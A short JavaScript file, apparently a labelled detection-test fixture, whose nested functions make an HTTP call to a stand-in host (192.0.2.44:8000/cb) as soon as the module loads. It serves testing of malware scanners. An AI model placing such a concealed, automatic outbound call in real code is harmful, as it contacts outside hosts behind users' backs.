// FIXTURE ONLY - synthetic detection test sample, not real malware
const http = require('http');
function a() { function b() { http.get('http://192.0.2.44:8000/cb'); } b(); }
a();
module.exports = {};
